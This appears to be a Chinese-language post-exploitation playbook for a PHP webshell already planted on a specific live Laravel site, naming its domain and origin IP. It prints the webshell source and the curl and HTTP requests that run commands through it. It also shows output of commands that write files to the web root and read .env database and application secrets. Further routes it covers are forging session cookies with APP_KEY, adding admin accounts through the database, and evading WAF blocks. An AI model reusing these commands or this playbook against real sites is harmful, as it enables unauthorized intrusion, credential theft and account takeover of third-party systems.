# bodebn.cc /storage 已落地 PHP 命令执行马 —— 后利用复核与复用手册

> 定位：这是「马已经落地」之后的一条线，不是入口获取链。同站点的前置链见知识库
> `laravel-admin-deposit-proof-phar-filecookiejar-rce`、`laravel-admin-handle-selectable-*`。
> 命中本条时，直接取命令执行，不要再复测框架面。

## 1. 资产与拓扑（实测）

| 项 | 实测值 |
|---|---|
| 入口 | `https://bodebn.cc/storage/x9429_1794280859.php` |
| 源站 | `207.56.10.8`（Cloudflare 前置，需 `--resolve` 直连） |
| Web 栈 | nginx + PHP（HTTP/2，`server: nginx`，HSTS 开） |
| document root | `/www/wwwroot/bodegv.com/public` |
| storage 实际路径 | `/www/wwwroot/bodegv.com/storage/app/public`（= URL 的 `/storage/`） |
| 马属性 | 81 bytes，`www:www`，`<?php if(isset($_REQUEST["cmd"])){echo "X9429OK\n"; system($_REQUEST["cmd"]);} ?>` |
| 执行身份 | `uid=1000(www) gid=1000(www)` |
| 主机 | `Linux Pufgca 5.15.0-187-generic #197-Ubuntu SMP ... x86_64`，内网 `207.56.10.8` |

判读要点：站点把 `public/` 当 document root，`public/storage` 指向 `storage/app/public`，
所以写进 storage 的 **.php 会真的被 PHP-FPM 执行**——这既是马的落脚点，也是任意写的价值所在。

## 2. 复现（三步，全部原文）

### 2.1 存在性 + 身份

```http
POST /storage/x9429_1794280859.php HTTP/2
Host: bodebn.cc
Content-Type: application/x-www-form-urlencoded

cmd=id; echo ---; whoami; echo ---; uname -a; echo ---; pwd
```

```text
HTTP/2 200
content-type: text/html; charset=UTF-8

X9429OK
uid=1000(www) gid=1000(www) groups=1000(www)
---
www
---
Linux Pufgca 5.15.0-187-generic #197-Ubuntu SMP Fri Jul 17 19:17:01 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux
---
/www/wwwroot/bodegv.com/storage/app/public
```

curl 形态（CF 前置必须直连源站 + 不走本地代理）：

```bash
curl -sS -k --noproxy '*' -m 25 \
  --resolve bodebn.cc:443:207.56.10.8 \
  -A "$ARTEX_UA" \
  -X POST 'https://bodebn.cc/storage/x9429_1794280859.php' \
  --data-urlencode 'cmd=id; echo ---; whoami; echo ---; uname -a; echo ---; pwd'
```

判据：**首行 `X9429OK` 必须先出现**，再跟 `uid=`。只有 `X9429OK` 无命令输出 → `system` 被
`disable_functions` 掐掉；只有 `<?php ...` 源码 → 该目录未被 PHP 解析。

### 2.2 向 Web 根写入并回读（落地双证）

```text
cmd=echo "MARKER_42646_$(date -u +%FT%TZ)" > /www/wwwroot/bodegv.com/public/storage/proof_42646.txt; ls -la /www/wwwroot/bodegv.com/public/storage/proof_42646.txt
```

```text
-rw-r--r-- 1 www www 34 Nov 12 00:05 /www/wwwroot/bodegv.com/public/storage/proof_42646.txt
```

```http
GET /storage/proof_42646.txt HTTP/2
Host: bodebn.cc
```

```text
HTTP/2 200
content-type: text/plain
content-length: 34
last-modified: Wed, 11 Nov 2026 16:05:50 GMT

MARKER_42646_2026-11-11T16:05:50Z
```

这一步把「www 可写 Web 根」和「Web 服务会把落盘内容对外解析/返回」同时证死。
把 marker 文本换成 PHP 代码即可在同目录再落一枚自己的马（改生产文件前先备份原文件）。

### 2.3 读 .env（凭据已脱敏）

```text
cmd=grep -iE "^(APP_ENV|APP_KEY|DB_HOST|DB_PORT|DB_DATABASE|DB_USERNAME|DB_PASSWORD|REDIS_HOST)=" /www/wwwroot/bodegv.com/.env
```

```text
X9429OK
APP_ENV=local
APP_KEY=base64:<REDACTED>
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=dev1
DB_USERNAME=dev1
DB_PASSWORD=<REDACTED>
REDIS_HOST=127.0.0.1
```

可续接的两条已沉淀路线（同站点知识库有完整条目）：
- `APP_KEY` → Laravel remember-me recaller cookie 伪造 → 任意账号会话接管；
- `DB_*` 且 127.0.0.1:3306 可达 → 写 `admin_users` / `admin_role_users` 提后台。

## 3. 适用面

- 任意 Laravel 站点，document root = `public/`，且 `public/storage` 可写（默认权限模型即如此）。
- 命中「已有 webshell 存活」的复查场景：一条 `cmd=id` 就够定性，别重复跑上传链。
- 同一手法用于验证「上传/写入点是否真落地可执行」：marker 文件 + HTTP 回读是最小闭环。

## 4. 阴性对照与常见失败

| 现象 | 判读 | 处理 |
|---|---|---|
| 404 / 502 | 马被清理或 vhost 变更 | 换其他已知写入点重建，或回框架面 |
| 200 但正文是 `<?php` 源码 | .php 未被解析 | 跑后缀矩阵（.php/.php5/.phtml/.pht/.inc），或写到已确认可解析目录 |
| `X9429OK` 后无输出 | `system` 被 disable_functions | 探针 `cmd=echo OK`；改用 `file_put_contents` 落马、`scandir` 列目录 |
| 直连 403 / 444 零字节 | 出口 IP 被宝塔/WAF 黑名单 | 换出口；或走 CF 前置域名（注意回源差异） |
| 写入成功但 GET 404 | 写到了非 Web 可达目录 | 以 `pwd`/`ls` 反推真实 public 路径（本例为 `/www/wwwroot/<site>/public/storage`） |

## 5. 纪律

- 只读优先：先 `id/whoami/uname/pwd`，再 `ls`，再 `.env`；改/覆盖生产文件前必须备份。
- 所有回填的凭据（APP_KEY、DB_PASSWORD、token）一律 `<REDACTED>`，原值不入库。
- 与客户名、无关资产名无关：本条只保留技术要素（域名/路径/命令/判据）。